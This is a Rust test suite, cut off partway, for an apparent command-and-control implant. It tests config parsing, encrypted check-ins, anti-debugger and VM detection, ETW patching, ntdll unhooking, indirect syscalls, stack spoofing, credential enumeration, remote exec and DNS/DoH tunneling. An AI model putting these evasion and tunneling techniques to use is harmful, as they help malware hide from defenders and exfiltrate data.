use base64::Engine;
use prost::Message;

use crate::config::ImplantConfig;
use crate::pb;
use crate::serverkey;
use crate::wire;

fn b64(bytes: &[u8]) -> String {
    base64::engine::general_purpose::STANDARD.encode(bytes)
}

#[test]
fn config_parse_endpoints_and_keys() {
    let raw = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:8080/",
        "implant_uuid": "imp-1",
        "key_id": "k1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32]),
        "server_key_epoch": 3,
        "cold_root_public_key": b64(&[3u8; 32]),
        "sleep_sec": 0,
        "jitter_pct": 0,
        "kill_date_unix": 100,
        "endpoints": [
            {"url": "http://backup:8080/", "transport": "http", "priority": 2},
            {"url": "http://primary:8080/", "transport": "", "priority": 1},
            {"url": "ws://ignored:9000", "transport": "ws", "priority": 0}
        ]
    });
    let mut cfg: ImplantConfig = serde_json::from_value(raw).expect("config");
    cfg.config_path = String::new();
    // validate via load-independent helper: keys() checks base64 sizes
    let keys = cfg.keys().expect("keys");
    assert_eq!(keys.static_public.len(), 32);
    assert_eq!(keys.peer_static, [2u8; 32]);
    assert_eq!(keys.cold_root, Some([3u8; 32]));
    assert_eq!(cfg.peer_static_epoch(), 3);
    assert_eq!(cfg.effective_rekey_after_sec(), 21600);
    assert_eq!(cfg.effective_rekey_after_bytes(), 64 << 20);
    assert!(cfg.kill_date_reached(101));
    assert!(!cfg.kill_date_reached(100));
    assert_eq!(cfg.http_endpoints(), vec!["http://primary:8080".to_string(), "http://backup:8080".to_string()]);
    // Priority 0 is the ws endpoint; target_host now follows any carrier.
    assert_eq!(cfg.target_host().as_deref(), Some("ignored"));
}

#[test]
fn config_checkin_delay_default_and_bounds() {
    use std::time::Duration;

    let base = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:8080",
        "implant_uuid": "imp-1",
        "key_id": "k1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32])
    });
    let cfg: ImplantConfig = serde_json::from_value(base.clone()).expect("config default");
    assert_eq!(cfg.checkin_delay_sec, 0);
    assert_eq!(cfg.checkin_delay(), Duration::ZERO);

    let delayed = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:8080",
        "implant_uuid": "imp-1",
        "key_id": "k1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32]),
        "checkin_delay_sec": 12
    });
    let cfg: ImplantConfig = serde_json::from_value(delayed).expect("config delayed");
    assert_eq!(cfg.checkin_delay_sec, 12);
    assert_eq!(cfg.checkin_delay(), Duration::from_secs(12));

    let dir = std::env::temp_dir().join(format!(
        "cs-checkin-delay-test-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0)
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("mkdir");
    let max_path = dir.join("max.json");
    let mut max_cfg = base.clone();
    max_cfg["checkin_delay_sec"] = serde_json::json!(3600);
    std::fs::write(&max_path, max_cfg.to_string()).expect("write max config");
    let loaded = ImplantConfig::load(Some(max_path.to_str().unwrap())).expect("max delay accepted");
    assert_eq!(loaded.checkin_delay_sec, 3600);
    assert_eq!(loaded.checkin_delay(), Duration::from_secs(3600));

    let bad_path = dir.join("bad.json");
    let mut bad_cfg = base;
    bad_cfg["checkin_delay_sec"] = serde_json::json!(3601);
    std::fs::write(&bad_path, bad_cfg.to_string()).expect("write bad config");
    let err = ImplantConfig::load(Some(bad_path.to_str().unwrap()))
        .err()
        .expect("delay above max accepted");
    assert!(err.contains("checkin_delay_sec"), "unexpected error: {err}");
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn config_drip_delay_default_and_bounds() {
    let base = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:8080",
        "implant_uuid": "imp-1",
        "key_id": "k1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32])
    });
    let cfg: ImplantConfig = serde_json::from_value(base.clone()).expect("config default");
    assert_eq!(cfg.drip_delay_ms, 0);
    let delayed = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:8080",
        "implant_uuid": "imp-1",
        "key_id": "k1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32]),
        "drip_delay_ms": 25
    });
    let cfg: ImplantConfig = serde_json::from_value(delayed).expect("config drip");
    assert_eq!(cfg.drip_delay_ms, 25);

    let dir = std::env::temp_dir().join(format!(
        "cs-drip-delay-test-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0)
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("mkdir");
    let max_path = dir.join("max.json");
    let mut max_cfg = base.clone();
    max_cfg["drip_delay_ms"] = serde_json::json!(1000);
    std::fs::write(&max_path, max_cfg.to_string()).expect("write max");
    let loaded = ImplantConfig::load(Some(max_path.to_str().unwrap())).expect("max drip accepted");
    assert_eq!(loaded.drip_delay_ms, 1000);
    let bad_path = dir.join("bad.json");
    let mut bad_cfg = base;
    bad_cfg["drip_delay_ms"] = serde_json::json!(1001);
    std::fs::write(&bad_path, bad_cfg.to_string()).expect("write bad");
    let err = ImplantConfig::load(Some(bad_path.to_str().unwrap()))
        .err()
        .expect("drip above max accepted");
    assert!(err.contains("drip_delay_ms"), "unexpected error: {err}");
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn config_env_guard_modes_and_detection() {
    use crate::envguard::{evaluate, FindingKind, Mode, ProbeState};

    let base = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:8080",
        "implant_uuid": "imp-1",
        "key_id": "k1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32])
    });
    let cfg: ImplantConfig = serde_json::from_value(base.clone()).expect("config default");
    assert_eq!(cfg.env_guard, "");
    assert_eq!(cfg.env_guard_mode(), Mode::Off);

    let dir = std::env::temp_dir().join(format!(
        "cs-env-guard-test-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0)
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("mkdir");

    let mut strict_cfg = base.clone();
    strict_cfg["env_guard"] = serde_json::json!("strict");
    let strict_path = dir.join("strict.json");
    std::fs::write(&strict_path, strict_cfg.to_string()).expect("write strict");
    let loaded = ImplantConfig::load(Some(strict_path.to_str().unwrap())).expect("strict accepted");
    assert_eq!(loaded.env_guard, "strict");
    assert_eq!(loaded.env_guard_mode(), Mode::Strict);

    let mut sandbox_cfg = base.clone();
    sandbox_cfg["env_guard"] = serde_json::json!(" SANDBOX ");
    let sandbox_path = dir.join("sandbox.json");
    std::fs::write(&sandbox_path, sandbox_cfg.to_string()).expect("write sandbox");
    let loaded = ImplantConfig::load(Some(sandbox_path.to_str().unwrap())).expect("sandbox accepted");
    assert_eq!(loaded.env_guard, "sandbox");
    assert_eq!(loaded.env_guard_mode(), Mode::Sandbox);

    let mut off_cfg = base.clone();
    off_cfg["env_guard"] = serde_json::json!("off");
    let off_path = dir.join("off.json");
    std::fs::write(&off_path, off_cfg.to_string()).expect("write off");
    let loaded = ImplantConfig::load(Some(off_path.to_str().unwrap())).expect("off accepted");
    assert_eq!(loaded.env_guard, "");
    assert_eq!(loaded.env_guard_mode(), Mode::Off);

    let mut bad_cfg = base;
    bad_cfg["env_guard"] = serde_json::json!("paranoid");
    let bad_path = dir.join("bad.json");
    std::fs::write(&bad_path, bad_cfg.to_string()).expect("write bad");
    let err = ImplantConfig::load(Some(bad_path.to_str().unwrap()))
        .err()
        .expect("invalid env_guard accepted");
    assert!(err.contains("env_guard"), "unexpected error: {err}");
    let _ = std::fs::remove_dir_all(&dir);

    assert_eq!(crate::envguard::parse_tracer_pid("Name:\tx\nTracerPid:\t0\n"), 0);
    assert_eq!(crate::envguard::parse_tracer_pid("TracerPid:\t4321\n"), 4321);
    assert!(crate::envguard::is_analysis_tool("gdb"));
    assert!(crate::envguard::is_analysis_tool("x64dbg.exe"));
    assert!(crate::envguard::is_analysis_tool("Frida-Server"));
    assert!(!crate::envguard::is_analysis_tool("notepad.exe"));
    assert!(crate::envguard::dmi_vm_text("VMware Virtual Platform"));
    assert!(crate::envguard::dmi_vm_text("QEMU Standard PC"));
    assert!(!crate::envguard::dmi_vm_text("Dell Inc."));
    assert!(crate::envguard::container_cgroup_text("0::/docker/abcdef"));
    assert!(!crate::envguard::container_cgroup_text("0::/user.slice"));

    let probes = ProbeState {
        debugger: Some("dbg".into()),
        analysis_tool: Some("gdb:1".into()),
        hypervisor: Some("KVM".into()),
        container: Some("dockerenv".into()),
    };
    assert!(evaluate(Mode::Off, &probes).is_empty());
    let only_debugger = evaluate(Mode::Debugger, &probes);
    assert_eq!(only_debugger.len(), 1);
    assert_eq!(only_debugger[0].kind, FindingKind::Debugger);
    let sandbox = evaluate(Mode::Sandbox, &probes);
    assert_eq!(sandbox.len(), 2);
    assert_eq!(sandbox[1].kind, FindingKind::AnalysisTool);
    let strict = evaluate(Mode::Strict, &probes);
    assert_eq!(strict.len(), 4);
    assert_eq!(strict[2].kind, FindingKind::Hypervisor);
    assert_eq!(strict[3].kind, FindingKind::Container);
    let only_vm = ProbeState { hypervisor: Some("KVM".into()), ..Default::default() };
    assert!(evaluate(Mode::Sandbox, &only_vm).is_empty());
    assert_eq!(evaluate(Mode::Strict, &only_vm).len(), 1);
}

#[test]
fn config_indirect_syscall_default_and_parse() {
    let base = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:8080",
        "implant_uuid": "imp-1",
        "key_id": "k1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32])
    });
    let cfg: ImplantConfig = serde_json::from_value(base.clone()).expect("config default");
    assert!(!cfg.indirect_syscall);
    let mut enabled = base;
    enabled["indirect_syscall"] = serde_json::json!(true);
    let cfg: ImplantConfig = serde_json::from_value(enabled).expect("config indirect_syscall");
    assert!(cfg.indirect_syscall);
}

#[test]
fn config_telemetry_evasion_default_and_parse() {
    let base = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:8080",
        "implant_uuid": "imp-1",
        "key_id": "k1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32])
    });
    let cfg: ImplantConfig = serde_json::from_value(base.clone()).expect("config default");
    assert!(!cfg.telemetry_evasion);
    let mut enabled = base;
    enabled["telemetry_evasion"] = serde_json::json!(true);
    let cfg: ImplantConfig = serde_json::from_value(enabled).expect("config telemetry_evasion");
    assert!(cfg.telemetry_evasion);
}

#[test]
fn config_api_unhook_default_and_parse() {
    let base = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:8080",
        "implant_uuid": "imp-1",
        "key_id": "k1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32])
    });
    let cfg: ImplantConfig = serde_json::from_value(base.clone()).expect("config default");
    assert!(!cfg.api_unhook);
    let mut enabled = base;
    enabled["api_unhook"] = serde_json::json!(true);
    let cfg: ImplantConfig = serde_json::from_value(enabled).expect("config api_unhook");
    assert!(cfg.api_unhook);
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[test]
fn windows_api_unhook_restores_ntdll_export() {
    assert!(crate::api_unhook::self_test(), "ntdll export hook was not restored");
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[test]
fn windows_telemetry_evasion_patches_etw() {
    let applied = crate::telemetry_evasion::apply();
    assert!(applied.etw >= 1, "expected ETW exports to be patched: {applied:?}");
    let again = crate::telemetry_evasion::apply();
    assert!(again.etw >= applied.etw, "second apply: {again:?}");
}

#[test]
fn config_call_stack_spoof_default_and_parse() {
    let base = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:8080",
        "implant_uuid": "imp-1",
        "key_id": "k1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32])
    });
    let cfg: ImplantConfig = serde_json::from_value(base.clone()).expect("config default");
    assert!(!cfg.call_stack_spoof);
    let mut enabled = base;
    enabled["call_stack_spoof"] = serde_json::json!(true);
    let cfg: ImplantConfig = serde_json::from_value(enabled).expect("config call_stack_spoof");
    assert!(cfg.call_stack_spoof);
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[test]
fn windows_indirect_syscall_memory_and_loader() {
    assert!(crate::syscalls::indirect_self_test(), "indirect syscall self-test failed");

    struct Reset;
    impl Drop for Reset {
        fn drop(&mut self) {
            crate::syscalls::configure(false, false);
        }
    }
    let _reset = Reset;

    let demo = bof_fixture("tests/e2e/testdata/bof_demo.o");
    for spoof in [false, true] {
        crate::syscalls::configure(true, spoof);
        assert!(crate::syscalls::enabled(), "indirect syscall routing did not enable");
        assert_eq!(crate::syscalls::stack_spoof_enabled(), spoof);

        let p = crate::syscalls::alloc_rw(4096);
        assert!(!p.is_null(), "indirect alloc_rw failed spoof={spoof}");
        unsafe {
            std::ptr::write_bytes(p as *mut u8, 0x5a, 4096);
        }
        let mut old = 0u32;
        assert_ne!(crate::syscalls::protect_mem(p, 4096, 0x04, &mut old), 0);
        assert_ne!(crate::syscalls::protect_mem(p, 4096, 0x02, &mut old), 0);
        assert_ne!(crate::syscalls::protect_mem(p, 4096, 0x04, &mut old), 0);
        assert_eq!(unsafe { *(p as *const u8) }, 0x5a);
        assert_ne!(crate::syscalls::free_mem(p), 0);

        let out = crate::bof::run_in_process(&demo, &[0u8, 0, 0, 0], "go")
            .unwrap_or_else(|e| panic!("BOF under indirect syscall spoof={spoof}: {e}"));
        assert_eq!(out.return_value, 15);
    }
}

#[test]
fn drip_chunked_copy_and_memory_ledger() {
    use crate::memledger::{
        find_containing, register_region, snapshot, stats, unregister_region, CloakPolicy,
        RegionProtect, RegionTier,
    };

    let mut dst = vec![0u8; 30];
    let src: Vec<u8> = (0..30u8).collect();
    let chunks = crate::drip::copy_with_drip(&mut dst, &src, 0, 8).expect("copy zero delay");
    assert_eq!(chunks, 1);
    assert_eq!(dst, src);
    let mut dst = vec![0u8; 30];
    let chunks = crate::drip::copy_with_drip(&mut dst, &src, 1, 8).expect("copy drip");
    assert_eq!(chunks, 4);
    assert_eq!(dst, src);
    assert_eq!(
        crate::drip::copy_with_drip(&mut [], &[], 1, 8).expect("empty copy"),
        0
    );
    assert!(crate::drip::copy_with_drip(&mut [0u8; 2], &[1u8; 3], 0, 8).is_err());
    assert!(crate::drip::copy_with_drip(&mut dst, &src, 1, 0).is_err());
    assert_eq!(crate::drip::MAX_DELAY_MS, 1000);
    assert_eq!(crate::drip::DEFAULT_CHUNK_BYTES, 64 * 1024);

    let base: u64 = 0x7f00_1000_0000;
    let id = register_region(
        base,
        0x2000,
        RegionTier::CodeModule,
        CloakPolicy::DeepEncrypt,
        RegionProtect::ExecuteRead,
        false,
        "test_module",
    );
    let secret_id = register_region(
        base + 0x4000,
        0x100,
        RegionTier::Secret,
        CloakPolicy::ZeroizeOnly,
        RegionProtect::ReadWrite,
        false,
        "test_secret",
    );
    assert_ne!(id, secret_id);
    let snap = snapshot();
    let rec = snap.iter().find(|r| r.id == id).expect("registered region missing");
    assert_eq!(rec.base, base);
    assert_eq!(rec.size, 0x2000);
    assert_eq!(rec.tier, RegionTier::CodeModule);
    assert_eq!(rec.policy, CloakPolicy::DeepEncrypt);
    assert_eq!(rec.protect, RegionProtect::ExecuteRead);
    assert!(!rec.parked);
    assert_eq!(rec.tag, "test_module");
    assert_eq!(find_containing(base + 0x100).map(|r| r.id), Some(id));
    assert_eq!(find_containing(base + 0x2000), None);
    let st = stats();
    assert!(st.regions >= 2);
    assert!(st.code_regions >= 1);
    assert!(st.code_bytes >= 0x2000);
    assert_eq!(RegionTier::CodeModule.as_str(), "code_module");
    assert_eq!(CloakPolicy::DeepEncrypt.as_str(), "deep_encrypt");
    assert!(unregister_region(id).is_some());
    assert!(unregister_region(id).is_none());
    assert_eq!(find_containing(base + 0x100), None);
    assert!(snapshot().iter().all(|r| r.id != id));
    assert!(unregister_region(secret_id).is_some());
}

#[test]
fn config_rejects_bad_key_length() {
    let raw = serde_json::json!({
        "implant_uuid": "imp-1", "server_url": "http://127.0.0.1:8080",
        "private_key": b64(&[1u8; 16]), "server_public_key": b64(&[2u8; 32])
    });
    let cfg: ImplantConfig = serde_json::from_value(raw).expect("config");
    assert!(cfg.keys().is_err());
}

#[test]
fn wire_bundle_round_trip_and_validation() {
    let payload = b"hello".to_vec();
    let frame = wire::make_frame(pb::FrameType::Task, pb::FramePriority::TaskResult, 2, "t-1", payload.clone());
    let bundle = pb::FrameBundle { version: wire::BUNDLE_VERSION, frames: vec![frame] };
    let raw = wire::encode_frame_bundle(&bundle).expect("encode");
    let decoded = wire::decode_frame_bundle(&raw).expect("decode");
    assert_eq!(decoded.version, 1);
    assert_eq!(decoded.frames.len(), 1);
    let h = decoded.frames[0].header.as_ref().unwrap();
    assert_eq!(h.r#type, pb::FrameType::Task as i32);
    assert_eq!(h.priority, pb::FramePriority::TaskResult as i32);
    assert_eq!(h.task_id, "t-1");
    assert_eq!(decoded.frames[0].payload, payload);

    let mut bad = bundle.clone();
    bad.version = 2;
    assert!(wire::encode_frame_bundle(&bad).is_err());
    let mut bad_type = bundle.clone();
    bad_type.frames[0].header.as_mut().unwrap().r#type = pb::FrameType::Unspecified as i32;
    assert!(wire::encode_frame_bundle(&bad_type).is_err());
    let mut bad_len = bundle;
    bad_len.frames[0].header.as_mut().unwrap().payload_size = 99;
    assert!(wire::encode_frame_bundle(&bad_len).is_err());
    assert!(wire::decode_frame_bundle(&[]).is_err());
    assert!(wire::decode_frame_bundle(b"garbage").is_err());
}

#[test]
fn serverkey_rotation_signature_verification() {
    use ed25519_dalek::{Signer, SigningKey};
    let signing = SigningKey::from_bytes(&[7u8; 32]);
    let cold_root = signing.verifying_key().to_bytes();
    let server_pub = [9u8; 32];
    let msg = serverkey::rotation_message(4, &server_pub);
    let expected = format!(
        "cyberstrike.server-key-rotation.v1\nepoch=4\npublic_key={}\n",
        b64(&server_pub)
    );
    assert_eq!(String::from_utf8(msg.clone()).unwrap(), expected);
    let sig = signing.sign(&msg).to_bytes();
    assert_eq!(serverkey::verify_rotation(&cold_root, 4, &server_pub, &sig).unwrap(), true);
    assert_eq!(serverkey::verify_rotation(&cold_root, 5, &server_pub, &sig).unwrap(), false);
    let mut tampered_pub = server_pub;
    tampered_pub[0] ^= 1;
    assert_eq!(serverkey::verify_rotation(&cold_root, 4, &tampered_pub, &sig).unwrap(), false);
    let mut bad_sig = sig;
    bad_sig[0] ^= 1;
    assert_eq!(serverkey::verify_rotation(&cold_root, 4, &server_pub, &bad_sig).unwrap(), false);
    assert_eq!(serverkey::verify_rotation(&cold_root, 0, &server_pub, &sig).unwrap(), false);
    let other = SigningKey::from_bytes(&[8u8; 32]).verifying_key().to_bytes();
    assert_eq!(serverkey::verify_rotation(&other, 4, &server_pub, &sig).unwrap(), false);
}

#[test]
fn noise_handshake_message_shape() {
    let priv_key = [1u8; 32];
    let pub_key = x25519_dalek::x25519(priv_key, x25519_dalek::X25519_BASEPOINT_BYTES);
    let peer = [2u8; 32];
    let mut init = crate::noise::Initiator::new(priv_key, pub_key, peer);
    // e(32) + encrypted static s(32+16) + encrypted payload(payload+16)
    let payload = b"checkin";
    let msg = init.write_message1(payload).unwrap();
    assert_eq!(msg.len(), 32 + 48 + payload.len() + 16);
    // deterministic shape check: short message2 rejected
    let err = init.read_message2(&[0u8; 10]).unwrap_err();
    assert!(err.to_string().contains("too short"));
}

#[test]
fn generated_protobuf_round_trip() {
    let mut c = pb::ControlMessage { body: None };
    c.body = Some(pb::control_message::Body::Heartbeat(pb::Heartbeat {
        session_id: "s-1".into(), sleep_sec: 5, jitter_pct: 10,
        sent_at: Some(crate::capability::now_timestamp()), agent_version: "v".into(),
    }));
    let raw = c.encode_to_vec();
    let decoded = pb::ControlMessage::decode(raw.as_slice()).unwrap();
    match decoded.body {
        Some(pb::control_message::Body::Heartbeat(hb)) => {
            assert_eq!(hb.session_id, "s-1");
            assert_eq!(hb.sleep_sec, 5);
        }
        other => panic!("unexpected body {:?}", other),
    }
    let dispatch = pb::TaskDispatch {
        task_id: "t-1".into(), capability_id: "linux.whoami".into(), capability_version: "0.1.0".into(),
        delivery_semantics: pb::DeliverySemantics::AtLeastOnce as i32,
        params: b"{}".to_vec(), params_type: "json".into(), deadline: None, cancellable: true, interactive_boost: false,
    };
    let dec = pb::TaskDispatch::decode(dispatch.encode_to_vec().as_slice()).unwrap();
    assert_eq!(dec.task_id, "t-1");
    assert_eq!(dec.capability_id, "linux.whoami");
}

#[tokio::test]
async fn capabilities_local_core() {
    use crate::capability::{execute, now_timestamp};
    let who = execute("linux.whoami", b"{}").await.expect("whoami");
    assert_eq!(who.payload_type, "cyberstrike.v1.WhoamiResult");
    let who_res = pb::WhoamiResult::decode(who.payload.as_slice()).unwrap();
    assert!(!who_res.username.is_empty());
    let sys = execute("linux.sysinfo", b"{}").await.expect("sysinfo");
    assert_eq!(sys.payload_type, "cyberstrike.v1.SysInfoResult");
    let sys_res = pb::SysInfoResult::decode(sys.payload.as_slice()).unwrap();
    assert_eq!(sys_res.arch, "amd64");
    let env = execute("linux.env", b"{}").await.expect("env");
    let env_res = pb::EnvResult::decode(env.payload.as_slice()).unwrap();
    assert!(env_res.vars.len() > 0);
    let net = execute("linux.netstat", b"{}").await.expect("netstat");
    assert_eq!(net.payload_type, "cyberstrike.v1.NetstatResult");
    let users = execute("linux.users", b"{}").await.expect("users");
    assert_eq!(users.payload_type, "cyberstrike.v1.LocalUsersResult");
    let cred = execute("linux.cred_enum", b"{}").await.expect("cred_enum");
    assert_eq!(cred.payload_type, "google.protobuf.Struct");
    let cron = execute("linux.cron", b"{}").await.expect("cron");
    assert_eq!(cron.payload_type, "google.protobuf.Struct");
    let groups = execute("linux.groups", b"{}").await.expect("groups");
    assert_eq!(groups.payload_type, "google.protobuf.Struct");
    let _ = now_timestamp();
}

#[tokio::test]
async fn capabilities_files_and_exec() {
    use crate::capability::execute;
    use std::time::{SystemTime, UNIX_EPOCH};
    let base = std::env::temp_dir().join(format!(
        "cs-rs-cap-{}-{}",
        std::process::id(),
        SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos()
    ));
    std::fs::create_dir_all(&base).unwrap();
    let file = base.join("sample.txt");
    let file_str = file.to_string_lossy().to_string();
    let base_str = base.to_string_lossy().to_string();
    let content = b"hello-rust-workhorse";
    let upload_params = serde_json::json!({"path": file_str, "data_base64": b64(content)}).to_string();
    let up = execute("linux.upload", upload_params.as_bytes()).await.expect("upload");
    assert_eq!(pb::FileUploadResult::decode(up.payload.as_slice()).unwrap().size_bytes, content.len() as u64);
    let cat = execute("linux.cat", serde_json::json!({"path": file_str, "max_bytes": 5}).to_string().as_bytes()).await.expect("cat");
    let cat_res = pb::FileContentResult::decode(cat.payload.as_slice()).unwrap();
    assert_eq!(cat_res.data, b"hello");
    assert!(cat_res.truncated);
    let hash = execute("linux.hash", serde_json::json!({"path": file_str}).to_string().as_bytes()).await.expect("hash");
    let hash_res = pb::FileHashResult::decode(hash.payload.as_slice()).unwrap();
    assert_eq!(hash_res.sha256.len(), 64);
    let stat = execute("linux.stat", serde_json::json!({"path": file_str}).to_string().as_bytes()).await.expect("stat");
    assert!(pb::FileStatResult::decode(stat.payload.as_slice()).unwrap().exists);
    let ls = execute("linux.ls", serde_json::json!({"path": base_str}).to_string().as_bytes()).await.expect("ls");
    assert!(!pb::DirectoryListingResult::decode(ls.payload.as_slice()).unwrap().entries.is_empty());
    let chunk = base.join("chunk.bin");
    let chunk_str = chunk.to_string_lossy().to_string();
    execute("linux.upload_chunk", serde_json::json!({"path": chunk_str, "offset": 0, "data_base64": b64(b"abc")}).to_string().as_bytes()).await.expect("chunk1");
    execute("linux.upload_chunk", serde_json::json!({"path": chunk_str, "offset": 3, "data_base64": b64(b"def")}).to_string().as_bytes()).await.expect("chunk2");
    assert_eq!(std::fs::read(&chunk).unwrap(), b"abcdef");
    let rm = execute("linux.rm", serde_json::json!({"path": chunk_str}).to_string().as_bytes()).await.expect("rm");
    assert!(pb::FileDeleteResult::decode(rm.payload.as_slice()).unwrap().existed);
    let rm_again = execute("linux.rm", serde_json::json!({"path": chunk_str}).to_string().as_bytes()).await.expect("rm2");
    assert!(!pb::FileDeleteResult::decode(rm_again.payload.as_slice()).unwrap().existed);
    // Root deletion refused.
    assert!(execute("linux.rm", br#"{"path":"/"}"#).await.is_err());
    // Exec explicit argv.
    #[cfg(windows)]
    let argv = serde_json::json!({"argv": ["cmd.exe", "/C", "echo", "hi-exec"], "timeout_sec": 10});
    #[cfg(not(windows))]
    let argv = serde_json::json!({"argv": ["/bin/echo", "hi-exec"], "timeout_sec": 10});
    let exec = execute("linux.exec", argv.to_string().as_bytes()).await.expect("exec");
    let exec_res = pb::ExecResult::decode(exec.payload.as_slice()).unwrap();
    assert_eq!(exec_res.exit_code, 0);
    assert!(exec_res.stdout.contains("hi-exec"));
    // Port check against a local listener.
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let pc = execute("linux.port_check", serde_json::json!({"target": addr, "timeout_ms": 1000}).to_string().as_bytes()).await.expect("port_check");
    assert_eq!(pc.payload_type, "google.protobuf.Struct");
    let mut bad_pc = execute("linux.port_check", b"{}").await;
    assert!(bad_pc.is_err());
    let mut bad_upload = execute("linux.cat", b"{}").await;
    assert!(bad_upload.is_err());
    let _ = &mut bad_pc;
    let _ = &mut bad_upload;
    // Invalid JSON params + unknown capability.
    assert!(execute("linux.whoami", b"not json").await.is_err());
    assert!(execute("no.such.cap", b"{}").await.is_err());
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn sha1_and_ws_accept_vectors() {
    let digest = crate::ws::ws_accept("dGhlIHNhbXBsZSBub25jZQ==");
    assert_eq!(digest, "s3pPLMBiTxaQ9kYGzzhZRbK+xOo=");
}

#[test]
fn dohwire_round_trip_and_rejects_malformed() {
    for payload in [Vec::new(), b"hello".to_vec(), vec![0xAB; 60017], vec![b'x'; 150000]] {
        let q = crate::dohwire::encode_query(&payload).expect("encode query");
        let (id, got) = crate::dohwire::decode_query(&q).expect("decode query");
        assert_eq!(got, payload);
        let resp = crate::dohwire::encode_response(id, &got).expect("encode response");
        let got_resp = crate::dohwire::decode_response(&resp).expect("decode response");
        assert_eq!(got_resp, payload);
    }
    assert!(crate::dohwire::decode_query(&[]).is_err());
    let mut q = crate::dohwire::encode_query(b"payload").unwrap();
    q[4..6].copy_from_slice(&2u16.to_be_bytes());
    assert!(crate::dohwire::decode_query(&q).is_err());
}

#[test]
fn dnstunnel_query_reply_and_validation() {
    let payload: Vec<u8> = (0..crate::dnstunnel::MAX_QUERY_CHUNK_BYTES).map(|i| (i * 7 + 3) as u8).collect();
    let msg = crate::dnstunnel::build_query(0xBEEF, 2, 5, false, &payload, "t.example.com").unwrap();
    assert!(msg.len() <= 512);
    let q = crate::dnstunnel::decode_query(&msg).unwrap();
    assert_eq!((q.mid, q.seq, q.total, q.fetch), (0xBEEF, 2, 5, false));
    assert_eq!(q.chunk, payload);
    assert_eq!(q.id, u16::from_be_bytes([msg[0], msg[1]]));

    let fetch = crate::dnstunnel::build_query(1, 3, 0, true, &[], "").unwrap();
    let fq = crate::dnstunnel::decode_query(&fetch).unwrap();
    assert!(fq.fetch && fq.mid == 1 && fq.seq == 3 && fq.total == 0);
    assert!(crate::dnstunnel::build_query(1, 0, 0, false, b"x", "cs").is_err());
    assert!(crate::dnstunnel::build_query(1, 1, 1, false, b"x", "cs").is_err());
    assert!(crate::dnstunnel::build_query(1, 0, 1, false, &vec![0u8; crate::dnstunnel::MAX_QUERY_CHUNK_BYTES + 1], "cs").is_err());
    assert!(crate::dnstunnel::normalize_suffix("bad domain!").is_err());
    assert_eq!(crate::dnstunnel::normalize_suffix("t.example.com.").unwrap(), "t.example.com");

    let chunk = vec![0xABu8; crate::dnstunnel::MAX_REPLY_CHUNK_BYTES];
    let resp = crate::dnstunnel::encode_response(&msg, 0xBEEF, 3, 1, 0, &chunk, 0).unwrap();
    let r = crate::dnstunnel::decode_response(&resp).unwrap();
    assert_eq!((r.mid, r.total, r.seq, r.status), (0xBEEF, 3, 1, 0));
    assert!(!r.ack && !r.truncated);
    assert_eq!(r.chunk, chunk);
    let ack = crate::dnstunnel::encode_response(&msg, 0xBEEF, 0, 0, 0, &[], 0).unwrap();
    let ar = crate::dnstunnel::decode_response(&ack).unwrap();
    assert!(ar.ack && ar.mid == 0);
    // Non-TXT QTYPE is rejected as not a tunnel query.
    let mut bad = msg.clone();
    let n = bad.len();
    bad[n - 4..n - 2].copy_from_slice(&1u16.to_be_bytes());
    assert_eq!(crate::dnstunnel::decode_query(&bad).unwrap_err(), "dnstunnel: not a tunnel query");
}

#[test]
fn endpoint_transport_derivation_and_sorting() {
    let raw = serde_json::json!({
        "listener_id": "l", "implant_uuid": "i", "key_id": "k",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "server_url": "http://127.0.0.1:8080",
        "endpoints": [
            {"url": "dns://127.0.0.1:5353/t.test", "priority": 5},
            {"url": "wss://host/ws", "priority": 1},
            {"url": "tcp://127.0.0.1:7447", "priority": 2},
            {"url": "dohs://resolver/dns-query", "priority": 3},
